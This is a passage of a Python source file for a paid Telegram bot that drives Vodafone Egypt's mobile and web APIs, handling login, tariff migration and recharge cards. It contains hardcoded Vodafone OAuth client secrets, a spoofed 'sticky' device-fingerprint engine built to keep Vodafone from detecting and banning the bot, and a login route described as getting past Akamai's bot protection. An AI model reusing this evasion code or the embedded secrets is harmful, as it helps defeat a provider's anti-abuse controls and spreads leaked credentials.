    "Flex_2024_627": {"rank": "1", "tariff_id": "627", "quota": "1,500"},
    "Flex_2024_629": {"rank": "2", "tariff_id": "629", "quota": "3,000"},
    "Flex_2024_631": {"rank": "3", "tariff_id": "631", "quota": "5,000"},
    "Flex_2024_633": {"rank": "4", "tariff_id": "633", "quota": "9,000"},
    "Flex_2024_637": {"rank": "5", "tariff_id": "637", "quota": "21,000"},
}

# معرّف منتج ريح بالك 14 قرش (من ريكوست التحويل الجديد)
FLEX_14PT_ENC_PRODUCT_ID = "ILJUBrPZx19/rw9iVnozIAER12um38aDteUIRuhzs2VT0NWxaJd12TPv06veKuHzyYDfYip9OCGjZUvB8MrjgqtoQWoN2UOCIFJaQZbRb1CQms1mNZfEDslMZPTsJS634xZBRuhFGdvEP2/+pM4Y5SHD473liGTLlQl+8JIG6mvop3RaUl1icI4kH9LkoHanZNRvApRC56AAgX+aJMz+5HTr0+10kqsvxJsWLpHj0+0pxxMUpSnr2A6aR4fI9c47U6JLrzaP6SViwUfYvIbihPFW3N6gHiAF29mtEsKXdf2b1V1X2zdRMmct0csJZ0g0Ah+NHTn66/NNR6KNZIxvt3t1yQQ17DugUm27Jc8ZmxVXUMjBeqKdgw=="

# رؤوس إضافية مطلوبة لريكوستات الويب الخاصة بالتحويل (من الريكوست الفعلي)
WEB_MIGRATION_EXTRA_HEADERS = {
    "x-dtreferer": "https://web.vodafone.com.eg/spa/flexHome",
}

# نظام 2021 / 2024
FLEX_2021_PRICES = [46, 69, 103, 150, 300]
FLEX_2024_PRICES = [52, 80, 115, 175, 345]

# قائمة كروت الفكة والمارد
CARDS_LIST = [
    "Fakka_2.5_Unite", "Fakka_2.5_Social",
    "Fakka_3_Unite", "Fakka_4.25_Unite", "Fakka_4.25_Social",
    "Fakka_6_NewUnite", "Fakka_7_Unite", "Fakka_7_Social",
    "Fakka_9_Unite", "Fakka_9_Social",
    "Fakka_10.5_Unite", "Fakka_11.5_Unite", "Fakka_12_Unite",
    "Fakka_13_Unite", "Fakka_15.5_Unite", "Fakka_16.5_Unite",
    "Fakka_17.5_Unite", "Fakka_19.5_NewUnite", "Fakka_26_Unite",
    "Mared_10_Minuts", "Mared_10_Flexs", "Mared_10_Social",
]

# خريطة أسماء الكروت العربية
CARD_NAMES = {
    "Fakka_2.5_Unite": "فكة 2.5 وحدات",
    "Fakka_2.5_Social": "فكة 2.5 سوشيال",
    "Fakka_3_Unite": "فكة 3 وحدات",
    "Fakka_4.25_Unite": "فكة 4.25 وحدات",
    "Fakka_4.25_Social": "فكة 4.25 سوشيال",
    "Fakka_6_NewUnite": "فكة 6 وحدات جديد",
    "Fakka_7_Unite": "فكة 7 وحدات",
    "Fakka_7_Social": "فكة 7 سوشيال",
    "Fakka_9_Unite": "فكة 9 وحدات",
    "Fakka_9_Social": "فكة 9 سوشيال",
    "Fakka_10.5_Unite": "فكة 10.5 وحدات",
    "Fakka_11.5_Unite": "فكة 11.5 وحدات",
    "Fakka_12_Unite": "فكة 12 وحدات",
    "Fakka_13_Unite": "فكة 13 وحدات",
    "Fakka_15.5_Unite": "فكة 15.5 وحدات",
    "Fakka_16.5_Unite": "فكة 16.5 وحدات",
    "Fakka_17.5_Unite": "فكة 17.5 وحدات",
    "Fakka_19.5_NewUnite": "فكة 19.5 وحدات جديد",
    "Fakka_26_Unite": "فكة 26 وحدات",
    "Mared_10_Minuts": "مارد 10 دقايق",
    "Mared_10_Flexs": "مارد 10 فليكس",
    "Mared_10_Social": "مارد 10 سوشيال",
}

# أقسام القائمة الرئيسية (المفتاح -> العنوان)
MAIN_SECTIONS = {
    "packages": " الباقات والعروض 📦",
    "system": " تحويل النظام 🔄",
    "family": " اداره العيله 👨‍👩‍👧‍👦",
    "internet": " باقات الإنترنت 🌐",
    "line": " الخط والرصيد ⚙️",
    "tools": " أدوات إضافية 🛠️",
    "account": " الحساب والاشتراك 🔐",
}

# ==============================================================================
#  أدوات مساعدة عامة
# ==============================================================================
_ARABIC_DIGITS_TRANS = str.maketrans("٠١٢٣٤٥٦٧٨٩۰۱۲۳۴۵۶۷۸۹", "01234567890123456789")


def normalize_phone(number: Any) -> str:
    """تنظيف رقم الموبايل من المسافات والرموز والأرقام العربية وتحويله لصيغة 01xxxxxxxxx."""
    raw = str(number or "").strip().translate(_ARABIC_DIGITS_TRANS)
    # نشيل أي حاجة مش رقم أو + (مسافات / شرطات / أقواس / نقاط)
    raw = re.sub(r"[^\d+]", "", raw)
    if raw.startswith("+"):
        raw = raw[1:]
    if raw.startswith("0020"):
        raw = raw[4:]
    elif raw.startswith("20") and len(raw) >= 12:
        raw = raw[2:]
    elif raw.startswith("2") and len(raw) == 12 and raw[1:3] == "01":
        raw = raw[1:]
    if raw.startswith("1") and len(raw) == 10:
        raw = "0" + raw
    return raw


def validate_phone(number: str) -> Tuple[bool, str]:
    """التحقق من صحة رقم موبايل مصري وقبول الصيغ الشائعة (+20 / 0020 / مسافات / أرقام عربية)."""
    normalized = normalize_phone(number)
    if not normalized:
        return False, "❌ ابعت رقم الموبايل الأول"
    if not normalized.isdigit():
        return False, "❌ الرقم لازم يكون أرقام بس"
    if len(normalized) != 11:
        return False, "❌ الرقم لازم يكون 11 رقم (مثال: 01012345678)"
    if not normalized.startswith("01"):
        return False, "❌ الرقم لازم يبدأ بـ 01"
    return True, normalized


def convert_to_local(phone: str) -> str:
    """تحويل 2010... إلى 010..."""
    if phone and phone.startswith("20") and len(phone) == 12:
        return "0" + phone[2:]
    return phone


def convert_to_intl(phone: str) -> str:
    """تحويل 010... إلى 2010..."""
    if phone and phone.startswith("0") and len(phone) == 11:
        return "20" + phone[1:]
    return phone


def mask_phone(phone: str) -> str:
    """إخفاء جزء من الرقم للعرض الآمن."""
    if not phone or len(phone) < 6:
        return phone or ""
    return phone[:4] + "****" + phone[-3:]


def _safe_str(val: Any) -> str:
    """تحويل آمن لنص بدون إرجاع كلمة 'None'."""
    return str(val).strip() if val is not None else ""


def translate_system(system_name: Optional[str]) -> str:
    """ترجمة اسم النظام الحقيقي لعرض عربي واضح بدل الأكواد الرقمية."""
    if not system_name:
        return "غير محدد"
    raw = str(system_name).strip()
    if not raw or raw.lower() == "none":
        return "غير محدد"

    # معالجة صيغ فليكس الديناميكية مثل Flex_300_2021 أو Flex 300 أو Flex_2024_637
    m = re.match(r"^Flex[_\s]+(\d+)(?:[_\s]+(\d{4}))?$", raw, re.IGNORECASE)
    if m:
        tier, year = m.group(1), m.group(2)
        return f"فليكس {tier}" + (f" ({year})" if year else "")

    m_fam = re.match(r"^Flex[_\s]+Family[_\s]+(\d{4})$", raw, re.IGNORECASE)
    if m_fam:
        return f"فليكس فاميلي ({m_fam.group(1)})"

    if raw in SYSTEM_TRANSLATIONS:
        return SYSTEM_TRANSLATIONS[raw]

    for key, value in SYSTEM_TRANSLATIONS.items():
        if key in raw:
            return value
    return raw.replace("_", " ")


def extract_jwt_userinfo(token: str) -> Dict[str, Any]:
    """استخراج كل بيانات الحساب الأساسية بدقة من payload التوكن (JWT)."""
    info: Dict[str, Any] = {}
    try:
        clean_tok = (token or "").replace("Bearer ", "").strip()
        parts = clean_tok.split(".")
        if len(parts) < 2:
            return info

        payload_b64 = parts[1] + "=" * ((4 - len(parts[1]) % 4) % 4)
        data = json.loads(base64.urlsafe_b64decode(payload_b64).decode("utf-8", errors="ignore"))
        if not isinstance(data, dict):
            return info

        ui = data.get("userInfo") if isinstance(data.get("userInfo"), dict) else {}

        first = _safe_str(ui.get("firstName") or data.get("given_name"))
        last = _safe_str(ui.get("lastName") or data.get("family_name"))
        full_name = f"{first} {last}".strip()
        if not full_name:
            for key in ("name", "fullName", "customerName"):
                cand = _safe_str(ui.get(key) or data.get(key))
                if cand and not cand.isdigit() and not cand.startswith(("01", "201")):
                    full_name = cand
                    break

        authorities = ui.get("authorities") if isinstance(ui.get("authorities"), list) else []
        role = _safe_str(ui.get("contractRole")).upper()
        is_owner = role == "OWNER" or "ROLE_OWNER" in authorities

        info = {
            "full_name": full_name,
            "first_name": first,
            "last_name": last,
            "msisdn": _safe_str(ui.get("msisdn")),
            "customer_id": _safe_str(ui.get("customerID")),
            "contract_id": _safe_str(ui.get("contractId")),
            "account_number": _safe_str(ui.get("accountNumber")),
            "service_class_name": _safe_str(ui.get("serviceClassName")),
            "service_class_code": _safe_str(ui.get("serviceClassCode") or data.get("serviceClassCode")),
            "contract_sub_type": _safe_str(ui.get("contractSubType")),
            "tariff_model_name": _safe_str(ui.get("tariffModelName")),
            "customer_type": _safe_str(ui.get("customerType") or ui.get("contractType")),
            "contract_status": _safe_str(ui.get("contractStatus")),
            "segment": _safe_str(ui.get("segmentValue")),
            "line_type": _safe_str(ui.get("lineType")),
            "price_group_type": _safe_str(ui.get("priceGroupType")),
            "email": _safe_str(ui.get("email") or data.get("email")),
            "is_owner": is_owner,
            "contract_role": role,
            "authorities": authorities,
            "azp": _safe_str(data.get("azp")),
            "exp": data.get("exp"),
        }
    except Exception:
        pass
    return info


def extract_name_from_jwt(token: str, fallback_name: str = "صديقي") -> str:
    """استخراج الاسم الكامل لصاحب الحساب من userInfo في التوكن."""
    ui = extract_jwt_userinfo(token)
    name = (ui.get("full_name") or "").strip()
    if name and not name.isdigit() and not name.startswith(("01", "201")):
        return name
    return (fallback_name or "صديقي").strip() or "صديقي"


def extract_tariff_from_jwt(token: str) -> Optional[str]:
    """استخراج اسم النظام الحقيقي (serviceClassName) قبل الكود الرقمي."""
    ui = extract_jwt_userinfo(token)
    return (
        ui.get("service_class_name")
        or ui.get("contract_sub_type")
        or ui.get("tariff_model_name")
        or ui.get("service_class_code")
        or None
    )


def token_expiry_from_response(data: Dict[str, Any]) -> datetime:
    """حساب وقت انتهاء الـ access_token بدقة من رد فودافون."""
    expires_in = int(data.get("expires_in", 3600) or 3600)
    # نعتمد على مدة صلاحية access_token نفسه مع هامش أمان 90 ثانية للتجديد المسبق
    return now_cairo() + timedelta(seconds=max(expires_in - 90, 120))


def human_duration(delta: timedelta) -> str:
    """تحويل مدة زمنية لنص عربي مقروء."""
    total = int(max(delta.total_seconds(), 0))
    days, rem = divmod(total, 86400)
    hours, rem = divmod(rem, 3600)
    minutes = rem // 60
    parts = []
    if days:
        parts.append(f"{days} يوم")
    if hours:
        parts.append(f"{hours} ساعة")
    if minutes and not days:
        parts.append(f"{minutes} دقيقة")
    return " و ".join(parts) or "أقل من دقيقة"


def fmt_money(value: Any) -> str:
    """تنسيق مبلغ مالي."""
    try:
        return f"{float(value):,.2f}"
    except Exception:
        return str(value)


def progress_bar(percent: float, width: int = 10) -> str:
    """شريط تقدم نصي أنيق (▰▱) لعرض نسبة الاستهلاك."""
    try:
        pct = max(0.0, min(100.0, float(percent)))
    except Exception:
        pct = 0.0
    filled = int(round(width * pct / 100.0))
    return "▰" * filled + "▱" * (width - filled) + f" {pct:.0f}%"


def format_ts_to_date(value: Any) -> str:
    """تحويل توقيت فودافون (ms / ثواني / نص ISO) إلى تاريخ مقروء."""
    if value in (None, ""):
        return ""
    try:
        if isinstance(value, (int, float)):
            ts = float(value)
            if ts > 10_000_000_000:  # مللي ثانية
                ts /= 1000.0
            dt = datetime.fromtimestamp(ts, tz=CAIRO_TZ) if CAIRO_TZ else datetime.fromtimestamp(ts)
            return dt.strftime("%Y-%m-%d")
    except Exception:
        pass
    text = str(value).strip()
    if text.isdigit() and len(text) >= 10:
        try:
            ts = float(text)
            if ts > 10_000_000_000:
                ts /= 1000.0
            dt = datetime.fromtimestamp(ts, tz=CAIRO_TZ) if CAIRO_TZ else datetime.fromtimestamp(ts)
            return dt.strftime("%Y-%m-%d")
        except Exception:
            pass
    match = re.search(r"(\d{4}-\d{2}-\d{2})", text)
    if match:
        return match.group(1)
    return text[:10]


def _tg_units(text: str) -> int:
    """عدد وحدات UTF-16 اللي تليجرام بيحسب بيها حد الرسالة (4096)."""
    return len(str(text or "").encode("utf-16-le")) // 2


def _truncate_utf16(text: str, limit: int) -> str:
    """تقصير النص بحيث لا يتجاوز حد تليجرام بوحدات UTF-16 (الإيموجي بتحسب 2)."""
    text = str(text or "")
    if _tg_units(text) <= limit:
        return text
    out = []
    used = 0
    for ch in text:
        w = len(ch.encode("utf-16-le")) // 2
        if used + w > limit:
            break
        out.append(ch)
        used += w
    return "".join(out)


def safe_truncate(text: str, limit: int = 3600) -> str:
    """تقصير النصوص الطويلة قبل إرسالها لتليجرام (بحد وحدات UTF-16)."""
    text = str(text or "")
    if _tg_units(text) <= limit:
        return text
    suffix = "\n\n… (تم الاختصار)"
    return _truncate_utf16(text, max(limit - _tg_units(suffix), 1)) + suffix


def clean_html_text(text: Optional[str]) -> str:
    """تنظيف أي وسوم HTML قادمة من فودافون."""
    if not text:
        return ""
    text = re.sub(r"<[^>]+>", "", str(text))
    return html.unescape(text).strip()


# ==============================================================================
#  حالات المحادثة (بديل ConversationHandler لسهولة التحكم)
# ==============================================================================
user_states: Dict[int, Dict[str, Any]] = {}

# سياق مؤقت لكل مستخدم (آخر عملية / قوائم / توكنات إضافية)
user_ctx: Dict[int, Dict[str, Any]] = defaultdict(dict)


def set_state(user_id: int, state: str, **kwargs: Any) -> None:
    """ضبط حالة المستخدم الحالية مع بيانات إضافية."""
    payload = {"state": state}
    payload.update(kwargs)
    user_states[user_id] = payload


def get_state(user_id: int) -> Optional[str]:
    st = user_states.get(user_id)
    return st.get("state") if st else None


def get_state_data(user_id: int) -> Dict[str, Any]:
    return user_states.get(user_id) or {}


def clear_state(user_id: int) -> None:
    user_states.pop(user_id, None)


def reset_user_context(user_id: int) -> None:
    """تفريغ الكاش المؤقت الخاص بالحساب (داشبورد/عروض/مسودات) عند تبديل الحساب."""
    user_ctx.pop(user_id, None)


def ctx_set(user_id: int, key: str, value: Any) -> None:
    user_ctx[user_id][key] = value


def ctx_get(user_id: int, key: str, default: Any = None) -> Any:
    return user_ctx[user_id].get(key, default)


def ctx_pop(user_id: int, key: str, default: Any = None) -> Any:
    return user_ctx[user_id].pop(key, default)


# قفل عمليات لكل مستخدم لمنع تكرار الضغط المتزامن
USER_OPERATION_LOCKS: Dict[int, asyncio.Lock] = {}


def get_user_operation_lock(user_id: int) -> asyncio.Lock:
    lock = USER_OPERATION_LOCKS.get(user_id)
    if lock is None:
        lock = asyncio.Lock()
        USER_OPERATION_LOCKS[user_id] = lock
    return lock


# ------------------------------------------------------------------------------
#  حماية من الضغط المزدوج (Single-Flight) للعمليات اللي بتخصم فلوس
# ------------------------------------------------------------------------------
INFLIGHT_ACTIONS: Dict[Tuple[int, str], float] = {}
INFLIGHT_TTL = 180.0


def claim_action(user_id: int, action: str, ttl: float = INFLIGHT_TTL) -> bool:
    """يحجز العملية للمستخدم. يرجّع False لو نفس العملية شغّالة بالفعل."""
    now_ts = time.time()
    stale = [k for k, ts in INFLIGHT_ACTIONS.items() if now_ts - ts > INFLIGHT_TTL]
    for k in stale:
        INFLIGHT_ACTIONS.pop(k, None)
    key = (user_id, action)
    if key in INFLIGHT_ACTIONS and now_ts - INFLIGHT_ACTIONS[key] < ttl:
        return False
    INFLIGHT_ACTIONS[key] = now_ts
    return True


def release_action(user_id: int, action: str) -> None:
    INFLIGHT_ACTIONS.pop((user_id, action), None)


def single_flight(action: str, ttl: float = INFLIGHT_TTL):
    """ديكوريتور يمنع تنفيذ نفس العملية مرتين في نفس الوقت لنفس المستخدم."""

    def decorator(func):
        @functools.wraps(func)
        async def wrapper(update: Update, user_id: int, *args: Any, **kwargs: Any):
            if not claim_action(user_id, action, ttl):
                await answer_callback(
                    update,
                    "⏳ العملية دي شغّالة بالفعل، استنى النتيجة الأول.",
                    alert=True,
                )
                return None
            try:
                return await func(update, user_id, *args, **kwargs)
            finally:
                release_action(user_id, action)

        return wrapper

    return decorator


# كاش النظام لكل رقم لتقليل الطلبات
SYSTEM_CACHE: Dict[str, Tuple[float, str]] = {}
SYSTEM_CACHE_TTL = 30


# ==============================================================================
#  رسائل الواجهة الثابتة
# ==============================================================================
CANCEL_ROW = [InlineKeyboardButton("❌ إلغاء", callback_data="cancel_action")]
BACK_MAIN = "🔙 رجوع للقائمة الرئيسية"

TXT_MAINTENANCE = "🛠️ البوت تحت الصيانة حالياً.\nجرّب تاني بعد شوية 🙏"
TXT_BANNED = "⛔ أنت محظور من استخدام البوت.\nتواصل مع الدعم لو حابب ترجع."
TXT_FORCE_JOIN = "🔔 لازم تنضم للقنوات دي الأول عشان تستخدم البوت:"
TXT_SUBSCRIPTION_REQUIRED = (
    "🔒 *البوت شغّال بنظام الاشتراك*\n"
    "━━━━━━━━━━━━━━━━\n"
    "اشتراكك انتهى أو لسه مش مفعّل.\n"
    "تواصل مع المالك لتفعيل اشتراكك 👇"
)


# ==============================================================================
#  القسم 2 : محرك مكافحة الحظر والشبكة (Anti-Ban & Network Engine)
# ==============================================================================
"""
كل طلبات فودافون لازم تمر من هنا:
  • بصمة جهاز ثابتة لكل رقم (Sticky Fingerprint)
  • جلسة requests ببول اتصالات 150 (مفصولة بين الموبايل والويب)
  • جلسة aiohttp مشتركة
  • طبقة طلبات غير متزامنة (to_thread) حتى لا يتجمد البوت
"""

# ------------------------------ إعداد البروكسي ------------------------------
PROXY_URL = (os.getenv("VODAFONE_PROXY") or "").strip()
if not PROXY_URL and TRUST_ENV_PROXY:
    PROXY_URL = (
        os.getenv("ALL_PROXY")
        or os.getenv("HTTPS_PROXY")
        or os.getenv("HTTP_PROXY")
        or ""
    ).strip()

PROXIES_DICT = {"http": PROXY_URL, "https": PROXY_URL} if PROXY_URL else None

# جلسات requests منفصلة لكل Thread: Session مش مضمون Thread-safe تحت التزامن العالي
_SESSION_TLS = threading.local()


def _socks_available() -> bool:
    try:
        import socks  # noqa: F401
        return True
    except Exception:
        return False


def create_turbo_session() -> requests.Session:
    """جلسة requests عالية الأداء مع إعادة المحاولة وبول اتصالات كبير."""
    session = requests.Session()
    retry_strategy = Retry(
        total=3,
        backoff_factor=0.5,
        status_forcelist=[500, 502, 503, 504],
        allowed_methods=["HEAD", "GET", "OPTIONS"],
        respect_retry_after_header=True,
    )
    adapter = HTTPAdapter(pool_connections=100, pool_maxsize=100, max_retries=retry_strategy)
    session.mount("https://", adapter)
    session.mount("http://", adapter)
    # متعتمدش تلقائياً على HTTP_PROXY/ALL_PROXY القديمة على السيرفرات
    session.trust_env = False
    if PROXIES_DICT:
        if PROXY_URL.lower().startswith("socks") and not _socks_available():
            logger.warning("VODAFONE_PROXY يستخدم SOCKS ومكتبة PySocks غير مثبتة — تم تجاهل البروكسي")
        else:
            session.proxies.update(PROXIES_DICT)
    return session


def get_thread_session(kind: str = "api") -> requests.Session:
    """يرجّع Session خاص بالـ Thread الحالي (نوع api أو web)."""
    sessions = getattr(_SESSION_TLS, "sessions", None)
    if sessions is None:
        sessions = {}
        _SESSION_TLS.sessions = sessions
    sess = sessions.get(kind)
    if sess is None:
        sess = create_turbo_session()
        sessions[kind] = sess
    return sess


# جلسة aiohttp مشتركة (تفادي استهلاك الرامات ومشاكل SSL)
GLOBAL_AIOHTTP_SESSION: Optional[aiohttp.ClientSession] = None


async def get_aiohttp_session() -> aiohttp.ClientSession:
    global GLOBAL_AIOHTTP_SESSION
    if GLOBAL_AIOHTTP_SESSION is None or GLOBAL_AIOHTTP_SESSION.closed:
        connector = aiohttp.TCPConnector(
            limit=100,
            limit_per_host=30,
            ssl=SSL_VERIFY,
            keepalive_timeout=30,
        )
        timeout = aiohttp.ClientTimeout(total=20, connect=8)
        GLOBAL_AIOHTTP_SESSION = aiohttp.ClientSession(connector=connector, timeout=timeout)
    return GLOBAL_AIOHTTP_SESSION


async def close_aiohttp_session() -> None:
    global GLOBAL_AIOHTTP_SESSION
    if GLOBAL_AIOHTTP_SESSION and not GLOBAL_AIOHTTP_SESSION.closed:
        await GLOBAL_AIOHTTP_SESSION.close()
    GLOBAL_AIOHTTP_SESSION = None


# ------------------------- محرك البصمة الثابتة -------------------------
DEVICE_PROFILES = [
    ("Samsung SM-A515F", "13", "2026.2.3", "1117"),
    ("Samsung SM-S918B", "14", "2026.4.1", "1139"),
    ("OPPO CPH2473", "13", "2026.3.1", "1125"),
    ("Xiaomi M2101K7AG", "12", "2026.1.2", "1105"),
    ("Realme RMX3630", "13", "2026.4.1", "1139"),
    ("Infinix X6833B", "13", "2026.2.3", "1117"),
    ("Vivo V2202", "14", "2026.3.1", "1125"),
    ("Samsung SM-A165F", "15", "2025.12.2", "1080"),
]

STICKY_FINGERPRINT_CACHE: Dict[str, Dict[str, str]] = {}


def get_sticky_fingerprint(msisdn: Optional[str] = None) -> Dict[str, str]:
    """
    يولّد بصمة جهاز ثابتة لكل رقم هاتف.
    نفس الرقم => نفس الـ device_id والـ digital_id في كل طلب
    (يمنع فودافون من كشف تغيّر الجهاز ويقلل الحظر).
    """
    if not msisdn:
        model, os_v, app_v, build_n = random.choice(DEVICE_PROFILES)
        return {
            "device_model": model,
            "os_version": os_v,
            "app_ver": app_v,
            "build_num": build_n,
            "device_id": "".join(random.choices("0123456789abcdef", k=16)),
            "digital_id": "".join(random.choices(string.ascii_uppercase + string.digits, k=13)),
        }

    msisdn = str(msisdn)
    if msisdn in STICKY_FINGERPRINT_CACHE:
        return STICKY_FINGERPRINT_CACHE[msisdn]

    seed_hash = hashlib.sha256(f"VF_STICKY_{msisdn}_SALT2026".encode()).hexdigest()
    profile_idx = int(seed_hash[:8], 16) % len(DEVICE_PROFILES)
    model, os_v, app_v, build_n = DEVICE_PROFILES[profile_idx]
    device_id = seed_hash[8:24]

    chars = string.ascii_uppercase + string.digits
    digital_id = "".join(
        chars[int(seed_hash[24 + i * 2: 26 + i * 2], 16) % len(chars)] for i in range(13)
    )

    fp = {
        "device_model": model,
        "os_version": os_v,
        "app_ver": app_v,
        "build_num": build_n,
        "device_id": device_id,
        "digital_id": digital_id,
    }
    STICKY_FINGERPRINT_CACHE[msisdn] = fp
    return fp


def build_base_headers(
    additional: Optional[Dict[str, str]] = None,
    *,
    fingerprint_msisdn: Optional[str] = None,
) -> Dict[str, str]:
    """هيدرات تطبيق فودافون الأساسية مع البصمة الثابتة للرقم."""
    msisdn = fingerprint_msisdn or (additional.get("msisdn") if additional else None)
    fp = get_sticky_fingerprint(msisdn)
    headers = {
        "User-Agent": "okhttp/4.12.0",
        "Connection": "Keep-Alive",
        "Accept": "application/json",
        "device-id": fp["device_id"],
        "x-agent-operatingsystem": fp["os_version"],
        "clientId": "AnaVodafoneAndroid",
        "x-agent-device": fp["device_model"],
        "x-agent-version": fp["app_ver"],
        "x-agent-build": fp["build_num"],
        "Accept-Language": "ar",
        "Content-Type": "application/json; charset=UTF-8",
        "digitalId": fp["digital_id"],
    }
    if additional:
        headers.update(additional)
    return headers


def build_web_headers(
    msisdn: Optional[str] = None,
    token: Optional[str] = None,
    *,
    lang: str = "EN",
    referer: str = "https://web.vodafone.com.eg/spa/flexHome",
    extra: Optional[Dict[str, str]] = None,
) -> Dict[str, str]:
    """هيدرات بوابة الويب المطابقة لأحدث ريكوستات web.vodafone.com.eg."""
    fp = get_sticky_fingerprint(msisdn)
    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/157.0.0.0 Mobile Safari/537.36"
        ),
        "Accept": "application/json",
        "Content-Type": "application/json",
        "Accept-Language": lang,
        "Origin": "https://web.vodafone.com.eg",
        "Referer": referer,
        "DNT": "1",
        "sec-ch-ua": '"Not-A.Brand";v="99", "Google Chrome";v="157", "Chromium";v="157"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "clientId": "WebsiteConsumer",
        "device-id": fp["device_id"],
        "digitalId": fp["digital_id"],
    }
    if msisdn:
        headers["msisdn"] = msisdn
    if token:
        clean_tok = token.replace("Bearer ", "").strip()
        headers["Authorization"] = f"Bearer {clean_tok}"
    if extra:
        headers.update(extra)
    return headers


# ------------------------- طبقة طلبات غير متزامنة -------------------------
async def async_request(
    method: str,
    url: str,
    *,
    headers: Optional[Dict[str, str]] = None,
    params: Optional[Dict[str, Any]] = None,
    json_body: Optional[Any] = None,
    data: Optional[Any] = None,
    timeout: int = 30,
    session: Optional[requests.Session] = None,
) -> Tuple[int, Any, str]:
    """
    ينفّذ طلب HTTP في Thread منفصل حتى لا يتجمد البوت.
    يفصل تلقائياً بين جلسة الويب وجلسة الموبايل، ويرجّع (status_code, json_or_None, raw_text).
    """
    if session is not None:
        sess = session
    elif "web.vodafone.com.eg" in url:
        sess = get_thread_session("web")
    else:
        sess = get_thread_session("api")
    read_timeout = max(5, int(timeout))
    total_timeout: Tuple[int, int] = (min(10, read_timeout), read_timeout)

    def _do() -> Tuple[int, Any, str]:
        try:
            resp = sess.request(
                method.upper(),
                url,
                headers=headers,
                params=params,
                json=json_body,
                data=data,
                timeout=total_timeout,
                verify=SSL_VERIFY,
            )
            raw = resp.text or ""
            try:
                parsed = resp.json()
            except Exception:
                parsed = None
            return resp.status_code, parsed, raw
        except requests.exceptions.Timeout:
            return 0, None, "TIMEOUT"
        except Exception as exc:  # noqa: BLE001
            return -1, None, f"ERR:{type(exc).__name__}:{exc}"

    return await asyncio.to_thread(_do)


_SAFE_REDACT_QS = ("code", "token", "password")


def _safe_url(url: str) -> str:
    """رابط آمن للتسجيل (بدون query parameters)."""
    try:
        parsed = urlparse(url)
        return f"{parsed.netloc}{parsed.path}"
    except Exception:
        return "-"


TRANSIENT_HTTP_STATUSES = {0, -1, 429, 500, 502, 503, 504}


async def _async_request_with_retry(
    method: str,
    url: str,
    *,
    headers: Optional[Dict[str, str]] = None,
    params: Optional[Dict[str, Any]] = None,
    json_body: Optional[Any] = None,
    data: Optional[Any] = None,
    timeout: int = 30,
    attempts: int = 3,
) -> Tuple[int, Any, str]:
    """نفس async_request لكن بإعادة محاولة أسّية مع jitter لأخطاء الشبكة/5xx/429 فقط."""
    status, body, raw = 0, None, ""
    total = max(1, int(attempts))
    for attempt in range(total):
        status, body, raw = await async_request(
            method, url, headers=headers, params=params,
            json_body=json_body, data=data, timeout=timeout,
        )
        if status not in TRANSIENT_HTTP_STATUSES or attempt >= total - 1:
            return status, body, raw
        delay = backoff_delay(attempt, base=0.8, cap=5.0)
        logger.warning(
            "[HTTP] %s %s transient status=%s attempt=%s/%s retry_in=%.2fs",
            method.upper(), _safe_url(url), status, attempt + 1, total, delay,
        )
        await asyncio.sleep(delay)
    return status, body, raw


# ==============================================================================
#  تسجيل الدخول (نظامان: التطبيق الأساسي + نظام الخصم)
# ==============================================================================
TOKEN_URL = "https://mobile.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"

# بيانات عميل التطبيق الأساسي (AnaVF)
CLIENT_MAIN = {
    "client_id": (os.getenv("VODAFONE_CLIENT_ID_MAIN") or "AnaVF").strip(),
    "client_secret": (os.getenv("VODAFONE_CLIENT_SECRET_MAIN") or "dca0pbLUWXVhXR266Gw1iT5rqwvvJQoN").strip(),
}
# بيانات عميل الخصم/الفليكس (ana-vodafone-app)
CLIENT_DISCOUNT = {
    "client_id": (os.getenv("VODAFONE_CLIENT_ID_DISCOUNT") or "ana-vodafone-app").strip(),
    "client_secret": (os.getenv("VODAFONE_CLIENT_SECRET_DISCOUNT") or "95fd95fb-7489-4958-8ae6-d31a525cd20a").strip(),
}


# مسار الويب (Authorization Code): بيستخدمه الموقع الرسمي، وبيعدّي
# حماية Akamai اللي بترفض requests العادي بـ403 على صفحات الويب.
WEB_AUTH_URL = "https://web.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/auth"
WEB_TOKEN_URL = "https://web.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"
WEB_LOGIN_CLIENT = "website"
WEB_LOGIN_REDIRECT = "https://web.vodafone.com.eg/ar/KClogin"


class _MobileLoginForbidden(Exception):
    """فودافون رفضت طلب التوكن من مسار التطبيق (403) قبل التحقق من الباسورد."""


class _MobileLoginTransient(Exception):
    """فشل مؤقت في مسار التطبيق (شبكة/5xx) — يستحق تجربة مسار الويب."""


class _InvalidCredentialsError(ValueError):
    """الرقم أو كلمة المرور مرفوضة فعلاً (401 invalid_grant) — مش خطأ شبكة."""


class _LoginProtocolError(ValueError):
    """رفض من فودافون مش سببه الباسورد (حساب مقفول/OTP/إعدادات عميل)."""


class _TransientLoginError(_MobileLoginTransient):
    """خطأ شبكة/SERVER مؤقت يستحق إعادة المحاولة مع backoff."""


WEB_BROWSER_HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"
    ),
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9,ar;q=0.8",
    "Upgrade-Insecure-Requests": "1",
}


def _visible_html_text(raw: str) -> str:
    """نص مقروء من HTML للتشخيص فقط (بدون سكربتات/ستايل)."""
    text = re.sub(r"<script.*?</script>", " ", raw or "", flags=re.I | re.S)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<[^>]+>", " ", text)
    return " ".join(text.split())


def _extract_authorization_code(urls: List[str]) -> str:
    """يستخرج code من أي URL في سلسلة التحويلات."""
    for url in urls:
        if not url:
            continue
        query = parse_qs(urlparse(url).query)
        if query.get("code"):
            return query["code"][0]
    return ""


def _classify_login_html(visible: str) -> int:
    """تحديد نوع رفض صفحة الدخول بدقة: 401 بيانات غلط، 423 حساب مقفول، 428 محتاج توثيق."""
    lowered = (visible or "").lower()
    if any(
        marker in lowered
